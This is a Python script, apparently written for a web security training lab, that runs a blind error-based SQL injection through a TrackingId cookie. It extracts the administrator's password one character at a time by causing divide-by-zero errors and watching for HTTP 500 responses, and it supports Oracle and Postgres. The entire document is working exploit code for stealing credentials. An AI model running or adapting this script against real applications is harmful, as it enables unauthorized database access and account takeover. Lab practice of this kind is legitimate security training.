import sys
import requests


if len(sys.argv) <4:
	sys.exit("usage: python3 blindTrueOrFalse <url> <trackingId> <DB type (e.g. Oracle or Postgres)")

url = sys.argv[1]
tracker = sys.argv[2]
password = []
pos = 1
s = requests.Session()
print("Searching for password...")

if sys.argv[3].lower() == "oracle":
	from_clause = "FROM dual"
else:
	from_clause = ""

while(len(password) == pos-1):
	for c in "abcdefghijklmnopqrstuvwxyz0123456789":
		inj_query = f"{tracker}' AND (SELECT CASE WHEN SUBSTR((SELECT password FROM users WHERE username = 'administrator'), {pos}, 1) = '{c}' THEN 1/0 ELSE 1 END {from_clause}) = 1--"

		r= s.get(url, cookies ={"TrackingId":inj_query})
		if r.status_code == 500:
			password.append(c)
			print(pos, c)
			break
	pos = pos+1

print(f"password = {''.join(password)}")
